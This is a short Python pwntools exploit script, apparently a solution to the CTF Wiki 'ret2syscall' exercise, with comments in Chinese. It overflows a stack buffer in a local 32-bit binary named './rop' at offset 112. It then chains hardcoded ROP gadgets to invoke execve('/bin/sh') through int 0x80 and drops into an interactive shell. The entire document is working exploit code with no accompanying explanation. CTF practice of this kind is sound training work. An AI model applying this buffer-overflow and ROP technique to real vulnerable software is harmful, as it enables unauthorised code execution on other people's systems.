#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF("./rop")
context.arch = "i386"
context.os = "linux"
context.log_level = "error"

# 栈缓冲区到保存的返回地址的偏移
offset = 112

# CTF Wiki 提供的 ROP gadgets
pop_eax_ret = 0x080bb196
pop_edx_ecx_ebx_ret = 0x0806eb90
int_0x80 = 0x08049421

# 程序中已有的 "/bin/sh" 字符串
binsh_addr = 0x080be408

# execve("/bin/sh", NULL, NULL)
# eax = 0x0b
# ebx = binsh_addr
# ecx = 0
# edx = 0

payload = flat(
    b"A" * offset,
    pop_eax_ret,
    0x0b,
    pop_edx_ecx_ebx_ret,
    0,
    0,
    binsh_addr,
    int_0x80
)

log.info(f"Payload length: {len(payload)}")

io = process(elf.path)
io.sendlineafter(b"What do you plan to do?\n", payload)
io.interactive()